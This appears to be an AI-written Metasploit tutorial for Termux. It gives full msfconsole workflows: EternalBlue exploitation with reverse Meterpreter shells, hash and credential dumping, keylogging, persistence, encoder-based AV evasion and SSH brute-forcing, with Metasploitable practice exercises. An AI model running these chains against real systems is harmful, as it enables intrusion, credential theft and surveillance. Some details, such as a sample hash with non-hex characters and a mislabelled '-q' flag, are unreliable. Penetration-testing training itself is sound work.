🌐 The Metasploit Framework - Complete Deep Dive

This is your comprehensive guide to understanding and mastering the Metasploit Framework on Termux.

---

📌 What is the Metasploit Framework?

The Metasploit Framework is the world's most widely used penetration testing platform. Developed by Rapid7, it's an open-source, Ruby-based framework that provides a structured environment for developing, testing, and executing exploit code against vulnerabilities.

Core Philosophy: Metasploit is not a single tool—it's an entire ecosystem of tools and techniques, all accessible through a unified interface. It contains:

· 2,300+ exploits
· 1,200+ auxiliary modules
· 400+ post-exploitation modules
· Hundreds of payloads and encoders

Why It Matters: Metasploit is the industry standard for:

· Validating vulnerabilities
· Simulating real-world attacks
· Security auditing and assessment
· Penetration testing training

---

🏗️ Architecture: The Core Components

Metasploit's power comes from its modular, layered architecture. Understanding these layers is key to mastering the framework.

The Five-Layer Foundation

```
┌─────────────────────────────────────────┐
│         Interfaces (msfconsole)         │  ← User Interaction Layer
├─────────────────────────────────────────┤
│            Plugins / Extensions          │  ← Customization Layer
├─────────────────────────────────────────┤
│              Modules                     │  ← The Heart of Metasploit
├─────────────────────────────────────────┤
│            Msf::Base                    │  ← Simplified API Layer
├─────────────────────────────────────────┤
│            Msf::Core                    │  ← Core Framework API
├─────────────────────────────────────────┤
│              Rex                        │  ← Foundation Layer
└─────────────────────────────────────────┘
```

Layer 1: Rex (Ruby Extension Library)

The foundation of Metasploit. Handles low-level operations:

· Network Sockets: TCP, UDP, HTTP, SSL connections
· Protocol Interactions: SMB, FTP, SSH, MySQL, etc.
· String Manipulation: Encoding, compression, encryption
· Misc: Logging, threading, exception handling

Why it matters: Rex provides the building blocks that all other layers depend on.

Layer 2: Msf::Core

The core framework API. Defines the fundamental classes:

· Msf::Exploit
· Msf::Auxiliary
· Msf::Post
· Msf::Payload
· Msf::Encoder
· Msf::Nop

These classes define how modules work and interact.

Layer 3: Msf::Base

A simplified, user-friendly API built on top of Msf::Core. It provides:

· Easier module interaction
· Simplified session management
· Helper functions for common tasks

Why it matters: This layer makes Metasploit accessible to developers and users alike.

Layer 4: Modules

The heart of Metasploit. These are the individual pieces of code you use to perform specific actions. Modules are categorized by type (exploits, payloads, scanners, etc.).

Layer 5: Interfaces

The different ways you interact with the framework:

· msfconsole: The primary, most powerful interactive interface
· msfcli: Command-line interface for scripting (deprecated)
· msfweb: Web-based interface (rarely used)
· msfdb: Database management

---

🧩 The Seven Module Types (In Detail)

Modules are categorized by their purpose. Understanding each type is essential for effective use.

1. Auxiliary Modules (Aux)

Purpose: Reconnaissance & Information Gathering

Auxiliary modules don't exploit vulnerabilities; they perform scanning, discovery, and brute-force attacks.

Common Auxiliary Modules:

Module Purpose
auxiliary/scanner/portscan/tcp TCP port scanning
auxiliary/scanner/smb/smb_version SMB version detection
auxiliary/scanner/http/dir_scanner Web directory brute-forcing
auxiliary/scanner/ssh/ssh_login SSH brute-force login
auxiliary/scanner/mysql/mysql_login MySQL brute-force login
auxiliary/scanner/ftp/anonymous Anonymous FTP access check
auxiliary/scanner/snmp/snmp_enum SNMP enumeration
auxiliary/scanner/dns/dns_enum DNS enumeration

Example Usage:

```ruby
# Inside msfconsole
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 192.168.1.0/24
msf6 auxiliary(scanner/portscan/tcp) > set THREADS 50
msf6 auxiliary(scanner/portscan/tcp) > run
```

---

2. Exploit Modules (Exploit)

Purpose: Vulnerability Exploitation

Exploit modules contain the actual code to leverage vulnerabilities. They deliver payloads to target systems.

Common Exploit Categories:

Category Examples
Windows exploit/windows/smb/ms17_010_eternalblue
Linux exploit/linux/http/apache_mod_cgi_bash_env_exec
Android exploit/android/browser/webview_addjavascriptinterface
Web Applications exploit/multi/http/struts2_content_type_ognl
Network Services exploit/multi/ssh/sshexec

Exploit Module Components:

· Rank: How reliable the exploit is (Excellent, Great, Good, Normal, Average, Low, Manual)
· Targets: Which OS/service versions are affected
· Platform: Target platform (Windows, Linux, etc.)
· Arch: Target architecture (x86, x64, etc.)
· Payload: What payload to deliver

Example Usage:

```ruby
# Inside msfconsole
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 192.168.1.100
msf6 exploit(windows/smb/ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.50
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LPORT 4444
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit
```

---

3. Payload Modules (Payload)

Purpose: The Code That Runs on Target

This is the code executed after a successful exploit. Payloads give you access and control.

Payload Categories:

A. Singles

Self-contained, standalone payloads that don't need a stager.

```
windows/adduser          → Creates a new user on Windows
linux/x86/exec           → Executes a command on Linux
```

B. Stagers

Small initial payloads that establish a connection back to the attacker. They download the larger stage payload.

```
windows/meterpreter/reverse_tcp   → Small stager that downloads Meterpreter
linux/x86/meterpreter/reverse_tcp → Linux version
```

C. Stages

The larger, more complex payload components downloaded by the stager.

```
windows/meterpreter   → The full Meterpreter payload
windows/shell         → Standard command shell
windows/vncinject     → VNC injection
```

The Most Famous Payload: Meterpreter

Meterpreter (Meta-Interpreter) is an advanced, feature-rich shell that provides:

Feature Description
File System Access Browse, upload, download files
Registry Access View and modify Windows registry
Process Management View, migrate, kill processes
Privilege Escalation Attempt to gain SYSTEM privileges
Password Dumping hashdump to extract password hashes
Keylogging Capture keystrokes
Screen Capture Take screenshots
Webcam Access Capture images from webcam
Microphone Access Record audio
Lateral Movement Pivot to other systems
Persistence Maintain access after reboot

Meterpreter Advantages:

· Runs entirely in memory (no disk writing)
· Encrypted communication
· Extensible (load additional extensions)
· Cross-platform support

Example Meterpreter Commands:

```
meterpreter > help              # Show all commands
meterpreter > sysinfo           # System information
meterpreter > getuid            # Current user
meterpreter > getprivs          # Current privileges
meterpreter > hashdump          # Dump password hashes
meterpreter > shell             # Spawn a system shell
meterpreter > upload file.txt   # Upload file
meterpreter > download file.txt # Download file
meterpreter > screenshot        # Take screenshot
meterpreter > webcam_snap       # Take webcam photo
meterpreter > keyscan_start     # Start keylogger
meterpreter > keyscan_dump      # Dump keystrokes
meterpreter > migrate 1234      # Migrate to another process
meterpreter > background        # Background session
```

---

4. Post-Exploitation Modules (Post)

Purpose: Post-Breach Activity

Once access is gained, these modules are used for further attacks, privilege escalation, lateral movement, and data gathering.

Common Post Modules:

Module Purpose
post/windows/gather/hashdump Dump password hashes
post/windows/gather/credentials/credential_manager Dump credentials from Credential Manager
post/windows/gather/enum_logged_on_users List logged-in users
post/windows/gather/enum_shares Enumerate network shares
post/windows/gather/enum_applications Installed applications
post/windows/escalate/getsystem Attempt privilege escalation
post/windows/manage/migrate Migrate to another process
post/windows/manage/persistence Install persistence
post/linux/gather/enum_configs Gather Linux config files
post/linux/gather/hashdump Dump Linux password hashes

Example Usage:

```ruby
# Inside a Meterpreter session
meterpreter > background
[*] Backgrounding session 1...

msf6 > use post/windows/gather/hashdump
msf6 post(windows/gather/hashdump) > set SESSION 1
msf6 post(windows/gather/hashdump) > run
```

---

5. Encoder Modules (Encoder)

Purpose: Evasion & Obfuscation

Encoders modify payloads to avoid detection by antivirus and intrusion detection systems (IDS).

Common Encoders:

Encoder Purpose
x86/shikata_ga_nai Polymorphic XOR encoder (most popular)
x86/call4_dword_xor XOR encoder
x86/alpha_mixed Alphanumeric encoding
x86/unicode_upper Unicode encoding
x86/avoid_utf8_tolower UTF-8 case avoidance

How Encoders Work:

1. Take the original payload
2. Apply encoding/obfuscation algorithm
3. Add a decoder stub to the payload
4. The decoder stub runs first, decodes the payload, then executes it

Example Usage:

```ruby
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) > set ENCODER x86/shikata_ga_nai
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.50
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit
```

---

6. NOP Modules (Nop)

Purpose: Stability & Reliability

"No Operation" generators create sequences of instructions that do nothing. They ensure the payload executes correctly in memory.

Common NOP Generators:

· x86/opty2
· x86/single_byte
· x86/gnu_solaris_x86
· x86/solaris_x86

Why NOPs Matter:

· Position the payload correctly in memory
· Absorb CPU instruction offset variations
· Ensure reliable execution

---

7. Evasion Modules (Evasion)

Purpose: Advanced Evasion (Newer Feature)

Introduced in newer versions, these modules create entire attack payloads designed to evade modern security controls.

Example Evasion Module:

```
evasion/windows/cve-2019-1315
```

Creates a Word document that exploits a vulnerability while evading detection.

---

💻 The msfconsole Interface

msfconsole is the primary, most powerful interface. Let's explore its features.

Launching msfconsole

```bash
# On Termux
msfconsole

# With database support
msfconsole -q

# With a specific config file
msfconsole -c /path/to/config.rc
```

Console Layout

```
   _                                               _
  / \    _   _  _   _  _   _  _     _   _   _  _  \ \
 /  \  / \ / \/ \ / \/ \ / \/ \   / \ / \ / \/ \  \ \
| /\ |/ /\ |\ / \|\ / \|\ / \|\  |\ / \|\ / \|\ /  | |
| \/ | \/ | \| \/ | \/ | \/ | \| | \/ | \/ | \/   | |
 \___/_____/_____/_____/_____/_____/_____/_____/__/_/

       =[ metasploit v6.4.20-dev                          ]
+ -- --=[ 2368 exploits - 1242 auxiliary - 416 post       ]
+ -- --=[ 1401 payloads - 47 encoders - 11 nops           ]
+ -- --=[ 9 evasion                                       ]

msf6 >
```

Essential Commands

Command Purpose
help Show all commands
use [module] Select a module
show options Show module options
show payloads Show available payloads
show targets Show supported targets
set [OPTION] [VALUE] Set an option
setg [OPTION] [VALUE] Set a global option
unset [OPTION] Unset an option
run / exploit Execute the module
back Go back to the top level
search [keyword] Search for modules
info Show detailed module information
sessions List active sessions
sessions -i [ID] Interact with a session
jobs List running jobs
jobs -k [ID] Kill a job
db_connect Connect to database
db_nmap Run Nmap through database
workspace Manage workspaces
load Load a plugin
save Save current settings

Searching for Modules

```bash
# Search for Apache exploits
msf6 > search type:exploit name:apache

# Search for Windows exploits
msf6 > search type:exploit platform:windows

# Search for SMB exploits (Metasploitable 2)
msf6 > search type:exploit name:smb

# Search with multiple criteria
msf6 > search type:exploit platform:windows cve:2017
```

Using a Module

```bash
# Select a module
msf6 > use exploit/windows/smb/ms17_010_eternalblue

# Show available options
msf6 exploit(ms17_010_eternalblue) > show options

# Set required options
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 192.168.1.100
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > set LHOST 192.168.1.50
msf6 exploit(ms17_010_eternalblue) > set LPORT 4444

# Show all options again to verify
msf6 exploit(ms17_010_eternalblue) > show options

# Check if the target is vulnerable
msf6 exploit(ms17_010_eternalblue) > check

# Execute the exploit
msf6 exploit(ms17_010_eternalblue) > exploit
```

---

🗄️ Database Integration

Metasploit can connect to a database (PostgreSQL) to store scan results, hosts, services, and credentials.

Setting Up the Database

```bash
# On Termux
msfdb init

# Start PostgreSQL
pg_ctl -D /data/data/com.termux/files/usr/var/lib/postgresql start

# Connect to database
msf6 > db_connect msf@localhost/msf
```

Database Commands

Command Purpose
hosts List all hosts
services List all services
vulns List vulnerabilities
loot List loot (stolen data)
creds List credentials
workspace Manage workspaces
db_import Import scan results
db_export Export scan results
db_nmap Run Nmap and store results
db_autopwn Automate exploitation

Workspaces

Workspaces help organize different projects.

```bash
# Create a workspace
msf6 > workspace -a pentest_project

# Switch to workspace
msf6 > workspace pentest_project

# List workspaces
msf6 > workspace

# Delete workspace
msf6 > workspace -d pentest_project
```

---

🔌 Plugins & Extensions

Built-in Plugins

Plugin Purpose
nessus Integrate Nessus scanner
nexpose Integrate Nexpose scanner
wmap Web application assessment
db_tracker Database tracking
pcap_log PCAP logging

Meterpreter Extensions

```bash
# Load extensions inside Meterpreter
meterpreter > load kiwi         # Password recovery (Mimikatz)
meterpreter > load powershell   # PowerShell integration
meterpreter > load incognito    # Token manipulation
meterpreter > load sniffer      # Network sniffing
meterpreter > load scrape       # System scraping
```

---

🎯 Complete Practical Workflow

Step 1: Reconnaissance

```bash
# Launch msfconsole
msf6 > db_connect msf@localhost/msf

# Create a workspace
msf6 > workspace -a target_recon

# Scan with Nmap
msf6 > db_nmap -sV -p- 192.168.1.100

# Check discovered hosts
msf6 > hosts

# Check discovered services
msf6 > services
```

Step 2: Vulnerability Research

```bash
# Search for exploits for a service
msf6 > search type:exploit name:smb

# Get detailed information
msf6 > info exploit/windows/smb/ms17_010_eternalblue
```

Step 3: Select and Configure Exploit

```bash
# Use the exploit
msf6 > use exploit/windows/smb/ms17_010_eternalblue

# Set options
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 192.168.1.100
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > set LHOST 192.168.1.50
msf6 exploit(ms17_010_eternalblue) > set LPORT 4444

# Check vulnerability
msf6 exploit(ms17_010_eternalblue) > check
```

Step 4: Exploit

```bash
# Execute
msf6 exploit(ms17_010_eternalblue) > exploit

# Success! You get a session
[*] Started reverse TCP handler on 192.168.1.50:4444
[*] Sending stage...
[*] Meterpreter session 1 opened
meterpreter >
```

Step 5: Post-Exploitation

```bash
# Get system information
meterpreter > sysinfo
[*] Computer: TARGET-PC
[*] OS: Windows 10 (Build 19044)
[*] Meterpreter: x64/windows

# Get user information
meterpreter > getuid
[*] Server username: DESKTOP\Admin

# Get privileges
meterpreter > getprivs
[*] Enabled: SeDebugPrivilege, SeImpersonatePrivilege

# Dump password hashes
meterpreter > hashdump
[*] Dumping password hashes...
Administrator:500:aad3b435b51404eeaad3b435b51404ee:1a8c8d3b5b3c4c5d6e7f8g9h0i1j2k3l:::

# Migrate to another process (stability)
meterpreter > migrate 1234

# Take screenshot
meterpreter > screenshot

# Enable keylogging
meterpreter > keyscan_start

# Dump keystrokes
meterpreter > keyscan_dump

# Download files
meterpreter > download C:\Users\Admin\Documents\secret.txt

# Upload a persistence script
meterpreter > upload /path/to/persistence.ps1 C:\Temp\

# Get a shell
meterpreter > shell
C:\Users\Admin>
```

Step 6: Lateral Movement

```bash
# Background the session
meterpreter > background

# Use a post module to gather more information
msf6 > use post/windows/gather/enum_network
msf6 post(windows/gather/enum_network) > set SESSION 1
msf6 post(windows/gather/enum_network) > run

# Use a post module to enumerate shares
msf6 > use post/windows/gather/enum_shares
msf6 post(windows/gather/enum_shares) > set SESSION 1
msf6 post(windows/gather/enum_shares) > run

# Use a post module to gather credentials
msf6 > use post/windows/gather/credentials/credential_manager
msf6 post(windows/gather/credentials/credential_manager) > set SESSION 1
msf6 post(windows/gather/credentials/credential_manager) > run
```

---

🎓 Practical Exercises with Metasploit

Exercise 1: Metasploitable 2

Metasploitable 2 is a deliberately vulnerable Linux VM. It's perfect for practice.

Target:

· 192.168.1.101 (Metasploitable 2)

Steps:

```bash
# 1. Nmap scan
msf6 > db_nmap -sV -p- 192.168.1.101

# 2. Find exploits for SMB
msf6 > search type:exploit name:smb platform:linux

# 3. Test exploit
msf6 > use exploit/linux/samba/is_known_pipename
msf6 exploit(linux/samba/is_known_pipename) > set RHOSTS 192.168.1.101
msf6 exploit(linux/samba/is_known_pipename) > set PAYLOAD linux/x86/meterpreter/reverse_tcp
msf6 exploit(linux/samba/is_known_pipename) > set LHOST 192.168.1.50
msf6 exploit(linux/samba/is_known_pipename) > exploit
```

Exercise 2: Web Application Exploitation

Target: Metasploitable 2 (Web Services)

Steps:

```bash
# 1. Enumerate web directories
msf6 > use auxiliary/scanner/http/dir_scanner
msf6 auxiliary(scanner/http/dir_scanner) > set RHOSTS 192.168.1.101
msf6 auxiliary(scanner/http/dir_scanner) > set THREADS 20
msf6 auxiliary(scanner/http/dir_scanner) > run

# 2. Find exploit for PHP vulnerability
msf6 > search type:exploit name:php platform:linux

# 3. Exploit
msf6 > use exploit/unix/webapp/php_include
msf6 exploit(unix/webapp/php_include) > set RHOSTS 192.168.1.101
msf6 exploit(unix/webapp/php_include) > set PAYLOAD php/meterpreter/reverse_tcp
msf6 exploit(unix/webapp/php_include) > set LHOST 192.168.1.50
msf6 exploit(unix/webapp/php_include) > exploit
```

Exercise 3: Password Brute-Force

Steps:

```bash
# 1. SSH login brute-force
msf6 > use auxiliary/scanner/ssh/ssh_login
msf6 auxiliary(scanner/ssh/ssh_login) > set RHOSTS 192.168.1.101
msf6 auxiliary(scanner/ssh/ssh_login) > set USERNAME msfadmin
msf6 auxiliary(scanner/ssh/ssh_login) > set PASS_FILE /usr/share/wordlists/rockyou.txt
msf6 auxiliary(scanner/ssh/ssh_login) > set THREADS 10
msf6 auxiliary(scanner/ssh/ssh_login) > run

# 2. If successful, get a shell
# The module automatically opens a session
```

---

📊 Metasploit on Termux - Installation & Setup

Prerequisites

```bash
# Update packages
pkg update && pkg upgrade -y

# Install dependencies
pkg install unstable-repo
pkg install metasploit
```

Launching Metasploit

```bash
# Start Metasploit
msfconsole

# With database support
msfdb init
msfconsole
```

Troubleshooting

Issue Solution
msfconsole not found Install metasploit from unstable-repo
Database connection failed msfdb init && msfdb start
Out of memory Close other apps, use -q flag
Slow performance Expect this on mobile, use lightweight modules

---

🛡️ Ethical Usage Guidelines

The Metasploit Framework is a professional security tool. Use it ethically:

✅ DO:

· Test systems you own
· Test with explicit written permission
· Use in your own lab environment
· Practice on Metasploitable, VulnHub, HackTheBox
· Learn to defend systems
· Share knowledge responsibly

❌ DO NOT:

· Attack systems without permission
· Use for malicious purposes
· Spread exploits irresponsibly
· Share private data from tests
· Violate laws or policies

---

📚 Learning Resources

Practice Platforms

Platform Description
Metasploitable 2 Deliberately vulnerable Linux VM
HackTheBox Real-world pentest challenges
TryHackMe Beginner-friendly labs
VulnHub Vulnerable VMs to download
CTFtime Capture The Flag competitions

Documentation

```bash
# Built-in help
msf6 > help
msf6 > show commands

# Module help
msf6 > show info

# Online
# https://www.rapid7.com/research/metasploit/
# https://docs.rapid7.com/metasploit/
```

---

🚀 Quick Reference Card

Most Common Commands

```bash
# Launch
msfconsole
msfconsole -q
msfconsole -c /path/to/script.rc

# Search & Info
search type:exploit name:apache
info exploit/windows/smb/ms17_010_eternalblue
show options
show payloads
show targets

# Configuration
use [module]
set RHOSTS 192.168.1.100
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
setg [option] [value]     # global

# Execution
check                      # Check vulnerability
run                        # Run auxiliary module
exploit                    # Run exploit module
exploit -z                 # Run and background session

# Sessions
sessions
sessions -i 1              # Interact with session 1
sessions -k 1              # Kill session 1
sessions -u 1              # Upgrade to Meterpreter

# Database
db_connect msf@localhost/msf
db_nmap -sV 192.168.1.0/24
hosts
services
vulns
creds
workspace -a project_name
workspace project_name

# Meterpreter
help
sysinfo
getuid
getprivs
hashdump
shell
upload /local /remote
download /remote /local
screenshot
keyscan_start
keyscan_dump
migrate PID
background
```

---

The Metasploit Framework is a vast, powerful platform. Mastery comes from:

1. Understanding the architecture (modules, layers)
2. Practicing in safe environments (Metasploitable, VulnHub)
3. Following a structured methodology (recon → exploit → post-exploit)
4. Learning from each experience (successes and failures)

---

You now have a comprehensive understanding of the Metasploit Framework!

Would you like to:

· Learn about specific exploit modules?
· Practice a particular attack scenario?
· Understand a specific post-exploitation technique?
· Get more Termux-specific guidance?

Let me know and I'll guide you further! 🚀